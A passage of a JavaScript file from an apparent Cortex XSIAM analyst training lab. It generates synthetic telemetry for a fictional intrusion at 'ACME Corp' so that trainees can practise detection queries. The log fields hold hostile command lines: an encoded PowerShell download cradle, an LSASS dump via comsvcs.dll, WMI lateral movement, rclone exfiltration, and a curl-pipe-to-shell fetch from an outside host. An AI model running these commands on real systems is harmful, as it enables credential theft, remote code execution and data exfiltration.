// Autor: Athan Espinoza — XSIAM Analyst Lab (https://github.com/athomo001/xsiam-preparacion)
/**
 * Telemetría sintética para el Laboratorio XQL.
 *
 * Historia del caso "Operación Factura" (ACME Corp, 14-oct-2026, horas UTC):
 *  09:12  mrojas abre Factura_Oct.docm desde Outlook en WS-FIN-07
 *  09:13  WINWORD.EXE lanza powershell.exe -enc (descarga desde 185.220.101.47)
 *  09:14  powershell escribe upd.dll y la ejecuta con rundll32 (C2 beacon)
 *  09:16  persistencia en HKCU\...\Run
 *  09:20  volcado de LSASS con comsvcs.dll MiniDump
 *  09:31  movimiento lateral por WMI a SRV-FILE-02 con la cuenta svc_backup
 *  10:05  compresión con 7z y exfiltración con rclone hacia 45.137.21.9
 *  En paralelo: fuerza bruta en Okta contra jtorres desde 103.152.220.14
 *
 * Los nombres de datasets y campos siguen la nomenclatura de Cortex XSIAM
 * (xdr_data, panw_ngfw_traffic_raw, alerts, endpoints, xdm.*), simplificada.
 */
(function (root) {
  'use strict';

  const BASE = Date.UTC(2026, 9, 14, 0, 0, 0);
  const T = (hh, mm, ss = 0) => BASE + ((hh * 60 + mm) * 60 + ss) * 1000;

  // PRNG determinista (mulberry32) para que todos vean los mismos datos
  function rng(seed) {
    return function () {
      seed |= 0; seed = seed + 0x6D2B79F5 | 0;
      let t = Math.imul(seed ^ seed >>> 15, 1 | seed);
      t = t + Math.imul(t ^ t >>> 7, 61 | t) ^ t;
      return ((t ^ t >>> 14) >>> 0) / 4294967296;
    };
  }
  const rand = rng(20261014);
  const pick = arr => arr[Math.floor(rand() * arr.length)];
  const between = (a, b) => a + Math.floor(rand() * (b - a + 1));

  const HOSTS = {
    'WS-FIN-07': { ip: '10.10.20.57', os: 'AGENT_OS_WINDOWS', user: 'ACME\\mrojas' },
    'WS-HR-03': { ip: '10.10.20.33', os: 'AGENT_OS_WINDOWS', user: 'ACME\\cvaldes' },
    'WS-IT-01': { ip: '10.10.20.11', os: 'AGENT_OS_WINDOWS', user: 'ACME\\admin.soc' },
    'SRV-DC-01': { ip: '10.10.30.5', os: 'AGENT_OS_WINDOWS', user: 'NT AUTHORITY\\SYSTEM' },
    'SRV-FILE-02': { ip: '10.10.30.12', os: 'AGENT_OS_WINDOWS', user: 'NT AUTHORITY\\SYSTEM' },
    'SRV-WEB-01': { ip: '10.10.40.8', os: 'AGENT_OS_LINUX', user: 'www-data' },
    'MAC-DEV-04': { ip: '10.10.20.74', os: 'AGENT_OS_MAC', user: 'pmunoz' },
  };

  // ---------------------------------------------------------------
  // xdr_data
  // ---------------------------------------------------------------
  let seq = 1;
  const xdr = [];
  function ev(o) {
    const h = HOSTS[o.agent_hostname];
    xdr.push(Object.assign({
      _time: null,
      event_id: `EV-${String(seq++).padStart(5, '0')}`,
      agent_hostname: null,
      agent_ip_addresses: h ? h.ip : null,
      agent_os_type: h ? h.os : null,
      event_type: null,
      event_sub_type: null,
      actor_process_image_name: null,
      actor_process_command_line: null,
      actor_effective_username: h ? h.user : null,
      causality_actor_process_image_name: null,
      causality_actor_effective_username: h ? h.user : null,
      action_process_image_name: null,
      action_process_image_command_line: null,
      action_process_image_sha256: null,
      action_process_signature_status: null,
      action_file_name: null,
      action_file_path: null,
      action_registry_key_name: null,
      action_registry_value_name: null,
      action_remote_ip: null,
      action_remote_port: null,
      action_local_ip: h ? h.ip : null,
      action_external_hostname: null,
      dst_action_external_hostname: null,
    }, o));
  }

  // --- Cadena de ataque ---
  ev({ _time: T(9, 12, 4), agent_hostname: 'WS-FIN-07', event_type: 'FILE', event_sub_type: 'FILE_CREATE_NEW',
    actor_process_image_name: 'OUTLOOK.EXE', causality_actor_process_image_name: 'OUTLOOK.EXE',
    action_file_name: 'Factura_Oct.docm', action_file_path: 'C:\\Users\\mrojas\\AppData\\Local\\Microsoft\\Windows\\INetCache\\Content.Outlook\\Factura_Oct.docm' });
  ev({ _time: T(9, 12, 31), agent_hostname: 'WS-FIN-07', event_type: 'PROCESS', event_sub_type: 'PROCESS_START',
    actor_process_image_name: 'OUTLOOK.EXE', causality_actor_process_image_name: 'OUTLOOK.EXE',
    action_process_image_name: 'WINWORD.EXE', action_process_image_command_line: '"WINWORD.EXE" /n "C:\\Users\\mrojas\\...\\Factura_Oct.docm"',
    action_process_image_sha256: 'a1f3c09d7e2b44c18f6b2c3d9e0a7b6c5d4e3f2a1b0c9d8e7f6a5b4c3d2e1f00', action_process_signature_status: 'SIGNED' });
  ev({ _time: T(9, 13, 2), agent_hostname: 'WS-FIN-07', event_type: 'PROCESS', event_sub_type: 'PROCESS_START',
    actor_process_image_name: 'WINWORD.EXE', actor_process_command_line: '"WINWORD.EXE" /n Factura_Oct.docm', causality_actor_process_image_name: 'WINWORD.EXE',
    action_process_image_name: 'powershell.exe', action_process_image_command_line: 'powershell.exe -nop -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkA',
    action_process_image_sha256: 'de96a6e69944335375dc1ac238336066889d9ffc7d73628ef4fe1b1b160ab32c', action_process_signature_status: 'SIGNED' });
  ev({ _time: T(9, 13, 9), agent_hostname: 'WS-FIN-07', event_type: 'NETWORK', event_sub_type: 'NET_CONNECT',
    actor_process_image_name: 'powershell.exe', actor_process_command_line: 'powershell.exe -nop -w hidden -enc SQBFAFgA...', causality_actor_process_image_name: 'WINWORD.EXE',
    action_remote_ip: '185.220.101.47', action_remote_port: 443, action_external_hostname: 'cdn-update-check.com', dst_action_external_hostname: 'cdn-update-check.com' });
  ev({ _time: T(9, 14, 1), agent_hostname: 'WS-FIN-07', event_type: 'FILE', event_sub_type: 'FILE_WRITE',
    actor_process_image_name: 'powershell.exe', causality_actor_process_image_name: 'WINWORD.EXE',
    action_file_name: 'upd.dll', action_file_path: 'C:\\Users\\mrojas\\AppData\\Roaming\\upd.dll' });
  ev({ _time: T(9, 14, 22), agent_hostname: 'WS-FIN-07', event_type: 'PROCESS', event_sub_type: 'PROCESS_START',
    actor_process_image_name: 'powershell.exe', causality_actor_process_image_name: 'WINWORD.EXE',
    action_process_image_name: 'rundll32.exe', action_process_image_command_line: 'rundll32.exe C:\\Users\\mrojas\\AppData\\Roaming\\upd.dll,Start',
    action_process_image_sha256: '5b2c0e0b4f8a1b3a9c7d2e6f4a8b0c1d3e5f7a9b1c3d5e7f9a1b3c5d7e9f1a3b', action_process_signature_status: 'SIGNED' });
  ev({ _time: T(9, 15, 0), agent_hostname: 'WS-FIN-07', event_type: 'NETWORK', event_sub_type: 'NET_CONNECT',
    actor_process_image_name: 'rundll32.exe', actor_process_command_line: 'rundll32.exe C:\\Users\\mrojas\\AppData\\Roaming\\upd.dll,Start', causality_actor_process_image_name: 'WINWORD.EXE',
    action_remote_ip: '185.220.101.47', action_remote_port: 443, action_external_hostname: 'cdn-update-check.com', dst_action_external_hostname: 'cdn-update-check.com' });
  ev({ _time: T(9, 16, 40), agent_hostname: 'WS-FIN-07', event_type: 'REGISTRY', event_sub_type: 'REGISTRY_SET_VALUE',
    actor_process_image_name: 'rundll32.exe', causality_actor_process_image_name: 'WINWORD.EXE',
    action_registry_key_name: 'HKEY_CURRENT_USER\\Software\\Microsoft\\Windows\\CurrentVersion\\Run', action_registry_value_name: 'Updater' });
  ev({ _time: T(9, 20, 12), agent_hostname: 'WS-FIN-07', event_type: 'PROCESS', event_sub_type: 'PROCESS_START',
    actor_process_image_name: 'rundll32.exe', causality_actor_process_image_name: 'WINWORD.EXE',
    action_process_image_name: 'rundll32.exe', action_process_image_command_line: 'rundll32.exe C:\\Windows\\System32\\comsvcs.dll, MiniDump 624 C:\\Users\\Public\\ls.dmp full',
    action_process_signature_status: 'SIGNED' });
  ev({ _time: T(9, 20, 15), agent_hostname: 'WS-FIN-07', event_type: 'FILE', event_sub_type: 'FILE_CREATE_NEW',
    actor_process_image_name: 'rundll32.exe', causality_actor_process_image_name: 'WINWORD.EXE',
    action_file_name: 'ls.dmp', action_file_path: 'C:\\Users\\Public\\ls.dmp' });
  ev({ _time: T(9, 31, 5), agent_hostname: 'WS-FIN-07', event_type: 'PROCESS', event_sub_type: 'PROCESS_START',
    actor_process_image_name: 'rundll32.exe', causality_actor_process_image_name: 'WINWORD.EXE',
    action_process_image_name: 'WMIC.exe', action_process_image_command_line: 'wmic /node:10.10.30.12 /user:ACME\\svc_backup process call create "cmd.exe /c whoami > C:\\Windows\\Temp\\o.txt"',
    action_process_signature_status: 'SIGNED' });
  ev({ _time: T(9, 31, 6), agent_hostname: 'WS-FIN-07', event_type: 'NETWORK', event_sub_type: 'NET_CONNECT',
    actor_process_image_name: 'WMIC.exe', causality_actor_process_image_name: 'WINWORD.EXE',
    action_remote_ip: '10.10.30.12', action_remote_port: 135 });
  ev({ _time: T(9, 31, 8), agent_hostname: 'SRV-FILE-02', event_type: 'PROCESS', event_sub_type: 'PROCESS_START',
    actor_process_image_name: 'WmiPrvSE.exe', causality_actor_process_image_name: 'WmiPrvSE.exe',
    actor_effective_username: 'ACME\\svc_backup', causality_actor_effective_username: 'ACME\\svc_backup',
    action_process_image_name: 'cmd.exe', action_process_image_command_line: 'cmd.exe /c whoami > C:\\Windows\\Temp\\o.txt', action_process_signature_status: 'SIGNED' });
  ev({ _time: T(10, 2, 44), agent_hostname: 'SRV-FILE-02', event_type: 'PROCESS', event_sub_type: 'PROCESS_START',
    actor_process_image_name: 'WmiPrvSE.exe', causality_actor_process_image_name: 'WmiPrvSE.exe',
    actor_effective_username: 'ACME\\svc_backup', causality_actor_effective_username: 'ACME\\svc_backup',
    action_process_image_name: '7z.exe', action_process_image_command_line: '7z.exe a -pAcme2026! C:\\Windows\\Temp\\fin.7z D:\\Shares\\Finanzas\\*', action_process_signature_status: 'UNSIGNED' });
  ev({ _time: T(10, 5, 10), agent_hostname: 'SRV-FILE-02', event_type: 'PROCESS', event_sub_type: 'PROCESS_START',
    actor_process_image_name: 'WmiPrvSE.exe', causality_actor_process_image_name: 'WmiPrvSE.exe',
    actor_effective_username: 'ACME\\svc_backup', causality_actor_effective_username: 'ACME\\svc_backup',
    action_process_image_name: 'rclone.exe', action_process_image_command_line: 'rclone.exe copy C:\\Windows\\Temp\\fin.7z mega:bk --no-check-certificate', action_process_signature_status: 'UNSIGNED',
    action_process_image_sha256: '9f86d081884c7d659a2feaa0c55ad015a3bf4f1b2b0b822cd15d6c15b0f00a08' });
  ev({ _time: T(10, 5, 14), agent_hostname: 'SRV-FILE-02', event_type: 'NETWORK', event_sub_type: 'NET_CONNECT',
    actor_process_image_name: 'rclone.exe', causality_actor_process_image_name: 'WmiPrvSE.exe',
    actor_effective_username: 'ACME\\svc_backup', causality_actor_effective_username: 'ACME\\svc_backup',
    action_remote_ip: '45.137.21.9', action_remote_port: 443, action_external_hostname: 'g.api.mega.co.nz', dst_action_external_hostname: 'g.api.mega.co.nz' });
  // Un PowerShell legítimo de administración, para practicar falsos positivos
  ev({ _time: T(8, 45, 0), agent_hostname: 'WS-IT-01', event_type: 'PROCESS', event_sub_type: 'PROCESS_START',
    actor_process_image_name: 'explorer.exe', causality_actor_process_image_name: 'explorer.exe',
    action_process_image_name: 'powershell.exe', action_process_image_command_line: 'powershell.exe -File C:\\Scripts\\Inventario.ps1', action_process_signature_status: 'SIGNED' });
  ev({ _time: T(11, 2, 0), agent_hostname: 'WS-HR-03', event_type: 'PROCESS', event_sub_type: 'PROCESS_START',
    actor_process_image_name: 'explorer.exe', causality_actor_process_image_name: 'explorer.exe',
    action_process_image_name: 'PowerShell.exe', action_process_image_command_line: 'PowerShell.exe Get-Printer', action_process_signature_status: 'SIGNED' });
  // Linux web server: webshell sospechosa
  ev({ _time: T(13, 40, 3), agent_hostname: 'SRV-WEB-01', event_type: 'PROCESS', event_sub_type: 'PROCESS_START',
    actor_process_image_name: 'php-fpm', causality_actor_process_image_name: 'php-fpm',
    action_process_image_name: 'bash', action_process_image_command_line: 'bash -c curl -s http://198.51.100.23/x.sh | sh' });
  ev({ _time: T(13, 40, 4), agent_hostname: 'SRV-WEB-01', event_type: 'NETWORK', event_sub_type: 'NET_CONNECT',
    actor_process_image_name: 'curl', causality_actor_process_image_name: 'php-fpm',
    action_remote_ip: '198.51.100.23', action_remote_port: 80 });
  // Usuario vacío/nulo en eventos de sistema (para practicar limpieza de nulos)
  ev({ _time: T(6, 0, 0), agent_hostname: 'SRV-DC-01', event_type: 'PROCESS', event_sub_type: 'PROCESS_START',
    actor_process_image_name: 'services.exe', causality_actor_process_image_name: 'services.exe', actor_effective_username: '', causality_actor_effective_username: '',
    action_process_image_name: 'svchost.exe', action_process_image_command_line: 'svchost.exe -k netsvcs', action_process_signature_status: 'SIGNED' });
  ev({ _time: T(6, 0, 1), agent_hostname: 'SRV-DC-01', event_type: 'PROCESS', event_sub_type: 'PROCESS_START',
    actor_process_image_name: 'services.exe', causality_actor_process_image_name: 'services.exe', actor_effective_username: null, causality_actor_effective_username: null,
    action_process_image_name: 'svchost.exe', action_process_image_command_line: 'svchost.exe -k LocalService', action_process_signature_status: 'SIGNED' });

  // --- Ruido benigno ---
  const BENIGN = [
    ['explorer.exe', 'chrome.exe', '"chrome.exe" --type=renderer'],
    ['explorer.exe', 'Teams.exe', 'Teams.exe --system-initiated'],
    ['explorer.exe', 'OUTLOOK.EXE', '"OUTLOOK.EXE"'],
    ['services.exe', 'svchost.exe', 'svchost.exe -k netsvcs -p'],
    ['explorer.exe', 'OneDrive.exe', 'OneDrive.exe /background'],
    ['explorer.exe', 'EXCEL.EXE', '"EXCEL.EXE" Presupuesto_Q4.xlsx'],
    ['svchost.exe', 'taskhostw.exe', 'taskhostw.exe'],
  ];
  const WIN_HOSTS = ['WS-FIN-07', 'WS-HR-03', 'WS-IT-01', 'SRV-DC-01', 'SRV-FILE-02'];
  const BENIGN_IPS = [['142.250.190.46', 'www.google.com'], ['52.112.0.10', 'teams.microsoft.com'], ['13.107.42.14', 'onedrive.live.com'], ['20.190.160.1', 'login.microsoftonline.com']];
  for (let i = 0; i < 70; i++) {
    const host = pick(WIN_HOSTS);
    const hh = between(7, 17), mm = between(0, 59), ss = between(0, 59);
    if (rand() < 0.62) {
      const [parent, img, cmd] = pick(BENIGN);
      ev({ _time: T(hh, mm, ss), agent_hostname: host, event_type: 'PROCESS', event_sub_type: 'PROCESS_START',
        actor_process_image_name: parent, causality_actor_process_image_name: parent,
        action_process_image_name: img, action_process_image_command_line: cmd, action_process_signature_status: 'SIGNED' });
    } else {
      const [ip, fqdn] = pick(BENIGN_IPS);
      const img = pick(['chrome.exe', 'Teams.exe', 'OneDrive.exe', 'svchost.exe']);
      ev({ _time: T(hh, mm, ss), agent_hostname: host, event_type: 'NETWORK', event_sub_type: 'NET_CONNECT',
        actor_process_image_name: img, causality_actor_process_image_name: img === 'svchost.exe' ? 'services.exe' : 'explorer.exe',
        action_remote_ip: ip, action_remote_port: 443, action_external_hostname: fqdn, dst_action_external_hostname: fqdn });
    }
  }
  ['/usr/bin/zsh', '/usr/local/bin/code', '/usr/bin/git'].forEach((img, i) => {
    ev({ _time: T(10 + i, 10, 0), agent_hostname: 'MAC-DEV-04', event_type: 'PROCESS', event_sub_type: 'PROCESS_START',
      actor_process_image_name: 'launchd', causality_actor_process_image_name: 'launchd',
      action_process_image_name: img.split('/').pop(), action_process_image_command_line: img });
  });
  xdr.sort((a, b) => a._time - b._time);

  // ---------------------------------------------------------------
  // panw_ngfw_traffic_raw (logs de tráfico de NGFW)
  // ---------------------------------------------------------------
  const fw = [];
  function flow(o) {
    fw.push(Object.assign({
      _time: null, source_ip: null, source_port: between(49152, 65535), dest_ip: null, dest_port: 443,
      app: 'ssl', action: 'allow', rule_matched: 'Outbound-Web', from_zone: 'trust', to_zone: 'untrust',
      source_user: null, bytes_sent: 0, bytes_received: 0, session_end_reason: 'tcp-fin', log_type: 'TRAFFIC',
    }, o));
  }
  flow({ _time: T(9, 13, 9), source_ip: '10.10.20.57', dest_ip: '185.220.101.47', source_user: 'acme\\mrojas', bytes_sent: 18200, bytes_received: 412000 });
  for (let i = 0; i < 6; i++) {
    flow({ _time: T(9, 15 + i * 5, 0), source_ip: '10.10.20.57', dest_ip: '185.220.101.47', source_user: 'acme\\mrojas', bytes_sent: between(2000, 4000), bytes_received: between(800, 1600) });
  }
  flow({ _time: T(10, 5, 14), source_ip: '10.10.30.12', dest_ip: '45.137.21.9', app: 'mega', rule_matched: 'Servers-Outbound', source_user: 'acme\\svc_backup', bytes_sent: 1887436800, bytes_received: 5242880 });
  flow({ _time: T(10, 18, 2), source_ip: '10.10.30.12', dest_ip: '45.137.21.9', app: 'mega', rule_matched: 'Servers-Outbound', source_user: 'acme\\svc_backup', bytes_sent: 734003200, bytes_received: 2097152 });
  [22, 23, 445, 3389, 8080, 3306].forEach((p, i) => {
    flow({ _time: T(3, 10, i * 3), source_ip: '198.51.100.23', dest_ip: '203.0.113.10', dest_port: p, app: 'incomplete', action: 'deny', rule_matched: 'Inbound-Default-Deny', from_zone: 'untrust', to_zone: 'dmz', bytes_sent: 74, bytes_received: 0, session_end_reason: 'policy-deny' });
  });
  [80, 443, 8443].forEach((p, i) => {
    flow({ _time: T(3, 12, i * 4), source_ip: '91.240.118.172', dest_ip: '203.0.113.10', dest_port: p, app: 'incomplete', action: 'deny', rule_matched: 'Inbound-Default-Deny', from_zone: 'untrust', to_zone: 'dmz', bytes_sent: 74, bytes_received: 0, session_end_reason: 'policy-deny' });
  });
  flow({ _time: T(13, 40, 4), source_ip: '10.10.40.8', dest_ip: '198.51.100.23', dest_port: 80, app: 'web-browsing', rule_matched: 'DMZ-Outbound', from_zone: 'dmz', bytes_sent: 620, bytes_received: 9400 });
  const internal = ['10.10.20.57', '10.10.20.33', '10.10.20.11', '10.10.20.74'];
  for (let i = 0; i < 40; i++) {
    const src = pick(internal);
    const r = rand();
    if (r < 0.25) {
      flow({ _time: T(between(7, 17), between(0, 59), between(0, 59)), source_ip: src, dest_ip: '8.8.8.8', dest_port: 53, app: 'dns', rule_matched: 'DNS-Policy', bytes_sent: between(60, 120), bytes_received: between(90, 300), session_end_reason: 'aged-out' });
    } else if (r < 0.85) {
      const [ip] = pick(BENIGN_IPS);
      flow({ _time: T(between(7, 17), between(0, 59), between(0, 59)), source_ip: src, dest_ip: ip, app: pick(['ssl', 'web-browsing', 'ms-teams', 'ms-onedrive']), bytes_sent: between(5000, 900000), bytes_received: between(20000, 9000000) });
    } else {
      flow({ _time: T(between(7, 17), between(0, 59), between(0, 59)), source_ip: src, dest_ip: '10.10.30.12', dest_port: 445, app: 'ms-ds-smb', rule_matched: 'Internal-Share', from_zone: 'trust', to_zone: 'servers', bytes_sent: between(10000, 40000000), bytes_received: between(10000, 900000) });
    }
  }
  flow({ _time: T(14, 2, 0), source_ip: '10.10.20.33', dest_ip: '104.21.55.3', app: 'bittorrent', action: 'deny', rule_matched: 'Block-P2P', bytes_sent: 300, bytes_received: 0, session_end_reason: 'policy-deny' });
  fw.sort((a, b) => a._time - b._time);

  // ---------------------------------------------------------------
  // panw_ngfw_threat_raw
  // ---------------------------------------------------------------
  const threats = [
    { _time: T(9, 13, 10), source_ip: '10.10.20.57', dest_ip: '185.220.101.47', dest_port: 443, threat_name: 'PowerShell Download Cradle', threat_category: 'code-execution', severity: 'high', action: 'alert', app: 'ssl', file_name: null },
    { _time: T(9, 15, 0), source_ip: '10.10.20.57', dest_ip: '185.220.101.47', dest_port: 443, threat_name: 'Cobalt Strike Beacon C2 Traffic Detection', threat_category: 'command-and-control', severity: 'critical', action: 'alert', app: 'ssl', file_name: null },
    { _time: T(3, 10, 0), source_ip: '198.51.100.23', dest_ip: '203.0.113.10', dest_port: 22, threat_name: 'TCP Port Scan', threat_category: 'scan', severity: 'medium', action: 'drop', app: 'incomplete', file_name: null },
    { _time: T(13, 40, 4), source_ip: '10.10.40.8', dest_ip: '198.51.100.23', dest_port: 80, threat_name: 'Generic Linux Downloader', threat_category: 'spyware', severity: 'high', action: 'alert', app: 'web-browsing', file_name: 'x.sh' },
    { _time: T(12, 1, 0), source_ip: '10.10.20.33', dest_ip: '142.250.190.46', dest_port: 443, threat_name: 'EICAR Test File', threat_category: 'virus', severity: 'low', action: 'reset-both', app: 'web-browsing', file_name: 'eicar.com' },
  ];

  // ---------------------------------------------------------------
  // okta_sso_raw (identidad)
  // ---------------------------------------------------------------
  const okta = [];
  for (let i = 0; i < 12; i++) {
    okta.push({ _time: T(4, 20, i * 7), eventType: 'user.session.start', outcome_result: 'FAILURE', outcome_reason: 'INVALID_CREDENTIALS', actor_alternateId: 'jtorres@acme.com', client_ipAddress: '103.152.220.14', client_geo_country: 'Vietnam' });
  }
  okta.push({ _time: T(4, 21, 30), eventType: 'user.session.start', outcome_result: 'SUCCESS', outcome_reason: null, actor_alternateId: 'jtorres@acme.com', client_ipAddress: '103.152.220.14', client_geo_country: 'Vietnam' });
  okta.push({ _time: T(4, 22, 10), eventType: 'user.mfa.factor.deactivate', outcome_result: 'SUCCESS', outcome_reason: null, actor_alternateId: 'jtorres@acme.com', client_ipAddress: '103.152.220.14', client_geo_country: 'Vietnam' });
  ['mrojas', 'cvaldes', 'pmunoz', 'jtorres', 'admin.soc'].forEach((u, i) => {
    okta.push({ _time: T(8, 2 + i * 3, 0), eventType: 'user.session.start', outcome_result: 'SUCCESS', outcome_reason: null, actor_alternateId: `${u}@acme.com`, client_ipAddress: '190.98.33.10', client_geo_country: 'Chile' });
  });
  for (let i = 0; i < 3; i++) {
    okta.push({ _time: T(8, 40 + i, 0), eventType: 'user.session.start', outcome_result: 'FAILURE', outcome_reason: 'INVALID_CREDENTIALS', actor_alternateId: 'cvaldes@acme.com', client_ipAddress: '190.98.33.10', client_geo_country: 'Chile' });
  }
  okta.sort((a, b) => a._time - b._time);

  // ---------------------------------------------------------------
  // alerts
  // ---------------------------------------------------------------
  const alerts = [
    { alert_id: 1001, _time: T(9, 13, 3), alert_name: 'Suspicious PowerShell Command Line', alert_source: 'XDR BIOC', severity: 'medium', host_name: 'WS-FIN-07', user_name: 'ACME\\mrojas', mitre_technique: 'T1059.001 - PowerShell', action: 'DETECTED', incident_id: 214, starred: true },
    { alert_id: 1002, _time: T(9, 13, 2), alert_name: 'Office process spawned a script interpreter', alert_source: 'XDR Analytics BIOC', severity: 'low', host_name: 'WS-FIN-07', user_name: 'ACME\\mrojas', mitre_technique: 'T1204.002 - Malicious File', action: 'DETECTED', incident_id: 214, starred: false },
    { alert_id: 1003, _time: T(9, 14, 25), alert_name: 'WildFire Malware', alert_source: 'XDR Agent', severity: 'high', host_name: 'WS-FIN-07', user_name: 'ACME\\mrojas', mitre_technique: 'T1218.011 - Rundll32', action: 'DETECTED', incident_id: 214, starred: true },
    { alert_id: 1004, _time: T(9, 15, 0), alert_name: 'Cobalt Strike Beacon C2 Traffic Detection', alert_source: 'Firewall', severity: 'critical', host_name: 'WS-FIN-07', user_name: 'ACME\\mrojas', mitre_technique: 'T1071.001 - Web Protocols', action: 'DETECTED', incident_id: 214, starred: true },
    { alert_id: 1005, _time: T(9, 20, 13), alert_name: 'Memory dumping with comsvcs.dll', alert_source: 'XDR BIOC', severity: 'high', host_name: 'WS-FIN-07', user_name: 'ACME\\mrojas', mitre_technique: 'T1003.001 - LSASS Memory', action: 'DETECTED', incident_id: 214, starred: true },
    { alert_id: 1006, _time: T(9, 31, 8), alert_name: 'Remote WMI process execution', alert_source: 'XDR Analytics', severity: 'medium', host_name: 'SRV-FILE-02', user_name: 'ACME\\svc_backup', mitre_technique: 'T1047 - Windows Management Instrumentation', action: 'DETECTED', incident_id: 214, starred: false },
    { alert_id: 1007, _time: T(10, 5, 14), alert_name: 'Large Upload to Cloud Storage (rclone)', alert_source: 'Correlation', severity: 'high', host_name: 'SRV-FILE-02', user_name: 'ACME\\svc_backup', mitre_technique: 'T1567.002 - Exfiltration to Cloud Storage', action: 'DETECTED', incident_id: 214, starred: true },
    { alert_id: 1008, _time: T(10, 5, 15), alert_name: 'Known malicious hash (TIM)', alert_source: 'XDR IOC', severity: 'medium', host_name: 'SRV-FILE-02', user_name: 'ACME\\svc_backup', mitre_technique: 'T1567.002 - Exfiltration to Cloud Storage', action: 'DETECTED', incident_id: 214, starred: false },
    { alert_id: 1009, _time: T(4, 21, 31), alert_name: 'Brute force followed by successful login', alert_source: 'Identity Analytics', severity: 'high', host_name: null, user_name: 'jtorres@acme.com', mitre_technique: 'T1110 - Brute Force', action: 'DETECTED', incident_id: 209, starred: false },
    { alert_id: 1010, _time: T(4, 22, 11), alert_name: 'MFA factor deactivated after suspicious login', alert_source: 'Correlation', severity: 'high', host_name: null, user_name: 'jtorres@acme.com', mitre_technique: 'T1556.006 - Multi-Factor Authentication', action: 'DETECTED', incident_id: 209, starred: false },
    { alert_id: 1011, _time: T(13, 40, 3), alert_name: 'Web server process spawned a shell', alert_source: 'XDR BIOC', severity: 'high', host_name: 'SRV-WEB-01', user_name: 'www-data', mitre_technique: 'T1505.003 - Web Shell', action: 'DETECTED', incident_id: 221, starred: false },
    { alert_id: 1012, _time: T(3, 10, 0), alert_name: 'TCP Port Scan', alert_source: 'Firewall', severity: 'medium', host_name: null, user_name: null, mitre_technique: 'T1046 - Network Service Discovery', action: 'PREVENTED (BLOCKED)', incident_id: 203, starred: false },
    { alert_id: 1013, _time: T(12, 1, 0), alert_name: 'EICAR Test File', alert_source: 'Firewall', severity: 'low', host_name: 'WS-HR-03', user_name: 'ACME\\cvaldes', mitre_technique: null, action: 'PREVENTED (BLOCKED)', incident_id: 218, starred: false },
    { alert_id: 1014, _time: T(11, 2, 1), alert_name: 'Rare process execution in organization', alert_source: 'XDR Analytics BIOC', severity: 'informational', host_name: 'WS-HR-03', user_name: 'ACME\\cvaldes', mitre_technique: 'T1059.001 - PowerShell', action: 'DETECTED', incident_id: 218, starred: false },
    { alert_id: 1015, _time: T(14, 2, 0), alert_name: 'P2P application blocked', alert_source: 'Firewall', severity: 'low', host_name: 'WS-HR-03', user_name: 'ACME\\cvaldes', mitre_technique: null, action: 'PREVENTED (BLOCKED)', incident_id: 218, starred: false },
  ];

  // ---------------------------------------------------------------
  // endpoints (inventario de agentes)
  // ---------------------------------------------------------------
  const endpoints = [
    { endpoint_name: 'WS-FIN-07', endpoint_type: 'AGENT_TYPE_WORKSTATION', os_type: 'AGENT_OS_WINDOWS', ip_address: '10.10.20.57', agent_version: '8.9.0.12345', endpoint_status: 'CONNECTED', operational_status: 'PROTECTED', is_isolated: 'AGENT_UNISOLATED', group_names: 'Finanzas', last_seen: T(14, 59, 0) },
    { endpoint_name: 'WS-HR-03', endpoint_type: 'AGENT_TYPE_WORKSTATION', os_type: 'AGENT_OS_WINDOWS', ip_address: '10.10.20.33', agent_version: '8.9.0.12345', endpoint_status: 'CONNECTED', operational_status: 'PROTECTED', is_isolated: 'AGENT_UNISOLATED', group_names: 'RRHH', last_seen: T(14, 58, 0) },
    { endpoint_name: 'WS-IT-01', endpoint_type: 'AGENT_TYPE_WORKSTATION', os_type: 'AGENT_OS_WINDOWS', ip_address: '10.10.20.11', agent_version: '8.9.0.12345', endpoint_status: 'CONNECTED', operational_status: 'PROTECTED', is_isolated: 'AGENT_UNISOLATED', group_names: 'TI', last_seen: T(14, 59, 30) },
    { endpoint_name: 'SRV-DC-01', endpoint_type: 'AGENT_TYPE_SERVER', os_type: 'AGENT_OS_WINDOWS', ip_address: '10.10.30.5', agent_version: '8.7.1.11020', endpoint_status: 'CONNECTED', operational_status: 'PARTIALLY_PROTECTED', is_isolated: 'AGENT_UNISOLATED', group_names: 'Servidores', last_seen: T(14, 59, 10) },
    { endpoint_name: 'SRV-FILE-02', endpoint_type: 'AGENT_TYPE_SERVER', os_type: 'AGENT_OS_WINDOWS', ip_address: '10.10.30.12', agent_version: '8.7.1.11020', endpoint_status: 'CONNECTED', operational_status: 'PROTECTED', is_isolated: 'AGENT_UNISOLATED', group_names: 'Servidores', last_seen: T(14, 59, 40) },
    { endpoint_name: 'SRV-WEB-01', endpoint_type: 'AGENT_TYPE_SERVER', os_type: 'AGENT_OS_LINUX', ip_address: '10.10.40.8', agent_version: '8.8.0.11800', endpoint_status: 'CONNECTED', operational_status: 'PROTECTED', is_isolated: 'AGENT_UNISOLATED', group_names: 'DMZ', last_seen: T(14, 57, 0) },
    { endpoint_name: 'MAC-DEV-04', endpoint_type: 'AGENT_TYPE_WORKSTATION', os_type: 'AGENT_OS_MAC', ip_address: '10.10.20.74', agent_version: '8.6.0.10500', endpoint_status: 'DISCONNECTED', operational_status: 'PROTECTED', is_isolated: 'AGENT_UNISOLATED', group_names: 'Desarrollo', last_seen: T(2, 10, 0) },
    { endpoint_name: 'WS-VENTAS-11', endpoint_type: 'AGENT_TYPE_WORKSTATION', os_type: 'AGENT_OS_WINDOWS', ip_address: '10.10.20.91', agent_version: '8.2.0.9000', endpoint_status: 'LOST', operational_status: 'UNPROTECTED', is_isolated: 'AGENT_UNISOLATED', group_names: 'Ventas', last_seen: BASE - 40 * 86400000 },
    { endpoint_name: 'WS-VENTAS-12', endpoint_type: 'AGENT_TYPE_WORKSTATION', os_type: 'AGENT_OS_WINDOWS', ip_address: '10.10.20.92', agent_version: '8.9.0.12345', endpoint_status: 'CONNECTED', operational_status: 'PROTECTED', is_isolated: 'AGENT_UNISOLATED', group_names: 'Ventas', last_seen: T(14, 50, 0) },
